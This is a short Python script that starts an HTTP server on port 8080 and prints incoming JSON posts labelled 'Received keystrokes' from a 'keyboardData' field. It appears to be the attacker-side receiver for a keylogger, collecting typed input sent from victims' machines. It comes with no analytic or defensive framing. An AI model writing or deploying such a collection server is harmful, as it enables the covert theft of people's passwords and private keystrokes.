from http.server import BaseHTTPRequestHandler, HTTPServer
import json

class RequestHandler(BaseHTTPRequestHandler):
    def _set_headers(self):
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        try:
            data = json.loads(post_data.decode('utf-8'))
            print("\n[+] Received keystrokes:")
            print(data.get('keyboardData', 'No data'))
        except json.JSONDecodeError:
            print("\n[!] Error: Invalid JSON received")
        
        self._set_headers()
        self.wfile.write(b"OK")

def run(server_class=HTTPServer, handler_class=RequestHandler, port=8080):
    server_address = ('', port)
    httpd = server_class(server_address, handler_class)
    print(f'[+] Starting HTTP server on port {port}...')
    httpd.serve_forever()

if __name__ == "__main__":
    run()